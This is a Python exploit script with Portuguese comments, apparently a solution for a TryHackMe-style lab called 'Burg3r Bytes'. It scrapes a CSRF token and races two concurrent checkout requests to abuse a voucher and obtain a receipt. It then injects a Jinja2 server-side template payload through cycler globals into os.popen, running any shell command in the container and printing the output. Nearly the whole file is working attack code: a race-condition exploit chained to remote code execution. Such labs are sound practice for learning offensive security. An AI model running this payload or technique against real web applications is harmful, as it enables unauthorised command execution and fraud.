#!/usr/bin/env python3
"""Obtem um recibo de Burg3r Bytes e testa comandos via SSTI no laboratorio."""

import argparse
import html
import re
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urljoin

import requests


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("base_url", help="Ex.: http://10.10.10.10")
    parser.add_argument("--command", default="id", help="Comando a executar no contêiner")
    args = parser.parse_args()
    base = args.base_url.rstrip("/") + "/"
    session = requests.Session()
    session.get(urljoin(base, "add-to-basket?itemid=TRYHACK3M"), timeout=15)
    page = session.get(urljoin(base, "checkout"), timeout=15)
    token = re.search(r'name="csrf_token"[^>]*value="([^"]+)', page.text)
    if not token:
        raise SystemExit("Campo CSRF nao encontrado")

    data = {"csrf_token": token.group(1), "name": "Teste",
            "voucher_code": "TRYHACK3M", "submit": "Checkout"}

    def checkout(_):
        return requests.post(urljoin(base, "checkout"), cookies=session.cookies,
                             data=data, allow_redirects=False, timeout=15)

    with ThreadPoolExecutor(max_workers=2) as pool:
        results = list(pool.map(checkout, range(2)))
    location = next((r.headers.get("Location") for r in results
                     if r.headers.get("Location", "").startswith("/receipt/")), None)
    if not location:
        raise SystemExit("Recibo nao apareceu; revise o voucher e repita o teste")

    receipt = location.split("?", 1)[0]
    print("Recibo:", urljoin(base, receipt))
    payload = "{{cycler.__init__.__globals__.os.popen(" + repr(args.command) + ").read()}}"
    response = session.get(urljoin(base, receipt), params={"name": payload}, timeout=15)
    rendered = re.search(r"<strong>(.*?)</strong>", response.text, re.S)
    if not rendered:
        raise SystemExit(f"Resposta inesperada: HTTP {response.status_code}")
    print(html.unescape(rendered.group(1)))


if __name__ == "__main__":
    main()
